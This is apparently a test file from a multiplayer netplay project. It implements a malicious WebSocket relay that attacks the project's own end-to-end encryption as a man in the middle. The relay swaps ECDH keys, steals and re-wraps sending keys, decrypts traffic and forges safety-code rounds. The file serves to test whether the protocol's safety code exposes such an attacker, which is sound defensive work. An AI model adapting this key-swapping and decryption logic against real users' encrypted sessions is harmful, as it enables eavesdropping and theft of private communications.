// A malicious relay for tests: a WebSocket proxy in front of the real relay that knows the name
// and the password of a room (e.g. a weak password it guessed) and attacks the end-to-end
// encryption as a man in the middle. It replaces the ECDH public keys in the hello messages
// with its own, re-wraps the sending keys in the key messages, and so reads all data while
// passing it on unchanged. It also plays the rounds of the safety code towards every player
// (with `rounds`), as well as it can: it must commit to its numbers before it sees the
// player's, so the players end up with different codes. Without the right password it can only
// pass everything on.
//
// Also usable on its own, e.g. to watch the attack with two browsers (Server: ws://localhost:8096):
//   node tests/netplay/mitm-relay.mjs 8096 "lan party doom" "the password"

import { createServer } from 'node:http';
import { createHash } from 'node:crypto';
import { pathToFileURL } from 'node:url';

const root = new URL('../../site/js/', import.meta.url).href;
const {
  roomSecrets, sessionKeys, pairCipher, context, RoomCipher, importAesKey, toBase64, fromBase64, counterNonce, CONTROL, safetyCommit,
} = await import(root + 'netcrypt.js');

const enc = new TextEncoder();
const dec = new TextDecoder();
const hex = (b) => [...b].map((x) => x.toString(16).padStart(2, '0')).join('');
const fromHex = (h) => Uint8Array.from(h.match(/../g), (x) => parseInt(x, 16));

/**
 * @param {{port:number, room:string, guess?:string, rounds?:boolean, upstream?:string, log?:(text:string)=>void}} o
 *   guess: the password the attacker believes in; rounds: play the safety code rounds
 * @returns {Promise<{stats:object, read:string[], close:()=>void}>}
 */
export async function startMitm({ port, room, guess, rounds = true, upstream = 'ws://localhost:8090', log = () => {} }) {
  const secrets = await roomSecrets(room, guess);
  const M = await sessionKeys(); // the attacker's key pair, shown to everybody in place of the others
  const players = new Map(); // peer -> {session, pub} (the real keys)
  const sendKeys = new Map(); // peer -> stolen sending key
  const stats = { hellosSwapped: 0, keysStolen: 0, readMessages: 0, readPackets: 0, unreadable: 0, roundsPlayed: 0 };
  const read = []; // plain text the attacker read

  async function unseal(cipher, kind, from, sealed) {
    const plain = await cipher.open(sealed, context(kind, from));
    return { head: plain.slice(0, 20), body: plain.slice(20), session: hex(plain.subarray(4, 12)) };
  }
  /** Data sealed with a sending key: [8 bytes sequence number, top bit: for one member][sealed]. */
  async function openData(cipher, kind, from, to, sealed) {
    const head = sealed.subarray(0, 8);
    const direct = head[0] & 0x80;
    return cipher.openAt(counterNonce(CONTROL, head), sealed.subarray(8), context(kind, from, direct ? to : 0));
  }
  /** A handshake message as if `from` (with `session`) had sent it to everybody. */
  async function forge(from, session, data) {
    const head = new Uint8Array(20);
    head.set(fromHex(session), 4);
    head[19] = 1;
    const out = await reseal(secrets.cipher, 'h', from, head, enc.encode(JSON.stringify(data)));
    return JSON.stringify({ type: 'msg', from, data: `R${toBase64(out)}` });
  }
  async function reseal(cipher, kind, from, head, body) {
    const plain = new Uint8Array(20 + body.length);
    plain.set(head);
    plain.set(body, 20);
    return cipher.seal(plain, context(kind, from));
  }

  /** A text message from the relay to `victim`: attack the handshake, read the data. */
  async function downstream(victim, text) {
    let msg;
    try { msg = JSON.parse(text); } catch { return text; }
    if (msg.type === 'joined') victim.peer = msg.peer;
    if (msg.type !== 'msg' || typeof msg.data !== 'string') return text;
    const from = msg.from;
    const sealed = fromBase64(msg.data.slice(1));
    if (msg.data[0] === 'S') { // data: read it with the stolen sending key, pass it on unchanged
      const k = sendKeys.get(from);
      try {
        if (!k) throw new Error('no key');
        const body = await openData(k, 'm', from, victim.peer, sealed);
        stats.readMessages++;
        read.push(dec.decode(body));
        log(`READ message ${from} -> ${victim.peer}: ${dec.decode(body)}`);
      } catch { stats.unreadable++; }
      return text;
    }
    let u;
    try { u = await unseal(secrets.cipher, 'h', from, sealed); } catch { stats.unreadable++; return text; } // no room key
    const data = JSON.parse(dec.decode(u.body));
    if (data.netplay === 'hello') {
      players.set(from, { session: u.session, pub: fromBase64(data.pub) });
      data.pub = toBase64(M.pub); // the victim gets the attacker's key instead of the sender's
      stats.hellosSwapped++;
    } else if (data.netplay === 'key') {
      // Sealed by `from` with the pair key of its own key and "the victim's" key, which is M.
      const sender = players.get(from), target = players.get(victim.peer);
      if (!sender || !target) return text;
      const fromSender = await pairCipher(M.ecdh.privateKey, sender.pub, secrets.pairSalt, sender.session, target.session);
      const aad = context('k', fromHex(sender.session), fromHex(target.session));
      const raw = await fromSender.open(fromBase64(data.box), aad);
      if (!sendKeys.has(from)) {
        stats.keysStolen++;
        log(`stole the sending key of peer ${from}`);
      }
      sendKeys.set(from, new RoomCipher(await importAesKey(raw))); // also every new one after a member left
      const toVictim = await pairCipher(M.ecdh.privateKey, target.pub, secrets.pairSalt, target.session, sender.session);
      data.box = toBase64(await toVictim.seal(raw, aad));
    } else if (data.netplay === 'commit' || data.netplay === 'reveal') {
      return rounds ? null : text; // the others' rounds are about other keys: the attacker plays its own
    } else return text;
    const out = await reseal(secrets.cipher, 'h', from, u.head, enc.encode(JSON.stringify(data)));
    return JSON.stringify({ ...msg, data: `R${toBase64(out)}` });
  }

  async function downstreamBinary(victim, buf) {
    if (victim.path.includes('/eth')) return buf;
    const from = new DataView(buf.buffer, buf.byteOffset).getUint32(0);
    const k = sendKeys.get(from);
    try {
      if (!k) throw new Error('no key');
      const body = await openData(k, 'p', from, victim.peer, buf.slice(4));
      stats.readPackets++;
      if (stats.readPackets <= 3) log(`READ packet ${from} -> ${victim.peer}: ${body.length} bytes ${hex(body.subarray(0, 24))}…`);
      if (read.length < 1000) read.push(dec.decode(body));
    } catch { stats.unreadable++; }
    return buf;
  }

  /** The victim's own hello going up gives its real session and key (needed for the key boxes). */
  async function upstreamText(victim, text) {
    try {
      const msg = JSON.parse(text);
      if (msg.type === 'msg' && typeof msg.data === 'string' && msg.data[0] === 'R' && victim.peer) {
        const u = await unseal(secrets.cipher, 'h', victim.peer, fromBase64(msg.data.slice(1)));
        const data = JSON.parse(dec.decode(u.body));
        if (data.netplay === 'hello') players.set(victim.peer, { session: u.session, pub: fromBase64(data.pub) });
        // The safety code: towards this player the attacker is all the others. It has to commit
        // to its numbers when the player commits, and reveals them after the player's reveal.
        if (rounds && data.netplay === 'commit') {
          victim.numbers = new Map();
          for (const [peer, p] of players) {
            if (peer === victim.peer) continue;
            const random = toBase64(crypto.getRandomValues(new Uint8Array(16)));
            victim.numbers.set(peer, random);
            victim.inject(await forge(peer, p.session, { netplay: 'commit', epoch: data.epoch, round: data.round, c: await safetyCommit(data.epoch, data.round, p.session, random) }));
          }
          return null;
        }
        if (rounds && data.netplay === 'reveal') {
          for (const [peer, random] of victim.numbers ?? []) {
            victim.inject(await forge(peer, players.get(peer).session, { netplay: 'reveal', epoch: data.epoch, round: data.round, random }));
          }
          stats.roundsPlayed++;
          return null;
        }
      }
    } catch { /* not readable for the attacker */ }
    return text;
  }

  const sockets = new Set();
  const server = createServer().on('upgrade', (req, socket) => {
    sockets.add(socket);
    const accept = createHash('sha1').update(`${req.headers['sec-websocket-key']}258EAFA5-E914-47DA-95CA-C5AB0DC85B11`).digest('base64');
    // The Ethernet port carries the player's token as subprotocol: pass it on.
    const protocol = req.headers['sec-websocket-protocol'];
    socket.write(`HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: ${accept}\r\n${protocol ? `Sec-WebSocket-Protocol: ${protocol}\r\n` : ''}\r\n`);
    const victim = { peer: 0, path: req.url, inject: (text) => { downChain = downChain.then(() => socket.write(frame(1, Buffer.from(text)))).catch(() => {}); } };
    const up = new WebSocket(upstream + req.url, protocol ? [protocol] : undefined);
    up.binaryType = 'arraybuffer';
    const pending = [];
    let upChain = Promise.resolve();
    let downChain = Promise.resolve();
    up.onopen = () => { for (const p of pending.splice(0)) up.send(p); };
    up.onclose = () => socket.end();
    up.onerror = () => socket.destroy();
    up.onmessage = (e) => {
      const job = typeof e.data === 'string'
        ? downstream(victim, e.data).then((t) => (t === null ? null : frame(1, Buffer.from(t))))
        : downstreamBinary(victim, new Uint8Array(e.data)).then((b) => frame(2, Buffer.from(b)));
      downChain = downChain.then(() => job).then((f) => f && socket.write(f)).catch((err) => log(`error ${err.message}`));
    };
    const toUp = (data) => (up.readyState === WebSocket.OPEN ? up.send(data) : pending.push(data));
    readFrames(socket, (op, payload) => {
      if (op === 8) { socket.end(frame(8, Buffer.alloc(0))); up.close(); return; }
      if (op === 9) { socket.write(frame(10, payload)); return; }
      if (op === 1) {
        const text = payload.toString('utf8');
        upChain = upChain.then(() => upstreamText(victim, text)).then((t) => t !== null && toUp(t));
      } else if (op === 2) upChain = upChain.then(() => toUp(new Uint8Array(payload)));
    });
    socket.on('close', () => { sockets.delete(socket); up.close(); });
    socket.on('error', () => up.close());
  });
  await new Promise((resolve) => server.listen(port, resolve));
  log(`malicious relay on ${port} in front of ${upstream}, attacking room "${room}" with password "${guess}"`);
  return { stats, read, close: () => { for (const s of sockets) s.destroy(); server.close(); } };
}

// --- a minimal WebSocket server (no library) -----------------------------------------------

function frame(opcode, payload) {
  const len = payload.length;
  let head;
  if (len < 126) head = Buffer.from([0x80 | opcode, len]);
  else if (len < 65536) head = Buffer.from([0x80 | opcode, 126, len >> 8, len & 255]);
  else {
    head = Buffer.alloc(10);
    head[0] = 0x80 | opcode;
    head[1] = 127;
    head.writeBigUInt64BE(BigInt(len), 2);
  }
  return Buffer.concat([head, payload]);
}

/** Calls onMessage(opcode, payload) for every complete (unmasked, joined) message. */
function readFrames(socket, onMessage) {
  let buf = Buffer.alloc(0);
  let parts = [];
  let partOp = 0;
  socket.on('data', (chunk) => {
    buf = Buffer.concat([buf, chunk]);
    for (;;) {
      if (buf.length < 2) return;
      const fin = buf[0] & 0x80, op = buf[0] & 15, masked = buf[1] & 0x80;
      let len = buf[1] & 127, off = 2;
      if (len === 126) { if (buf.length < 4) return; len = buf.readUInt16BE(2); off = 4; }
      else if (len === 127) { if (buf.length < 10) return; len = Number(buf.readBigUInt64BE(2)); off = 10; }
      const mask = masked ? buf.subarray(off, off + 4) : null;
      if (masked) off += 4;
      if (buf.length < off + len) return;
      const payload = Buffer.from(buf.subarray(off, off + len));
      if (mask) for (let i = 0; i < payload.length; i++) payload[i] ^= mask[i & 3];
      buf = buf.subarray(off + len);
      if (op >= 8) { onMessage(op, payload); continue; } // control frames are never fragmented
      if (op !== 0) partOp = op;
      parts.push(payload);
      if (!fin) continue;
      const whole = Buffer.concat(parts);
      parts = [];
      onMessage(partOp, whole);
    }
  });
}

if (import.meta.url === pathToFileURL(process.argv[1]).href) {
  const [port = '8096', room = 'mitm test', guess = 'password'] = process.argv.slice(2);
  const m = await startMitm({ port: Number(port), room, guess, upstream: process.env.RELAY ?? 'ws://localhost:8090', log: (t) => console.log('[mitm]', t) });
  setInterval(() => console.log('[mitm] stats', JSON.stringify(m.stats)), 10000);
}
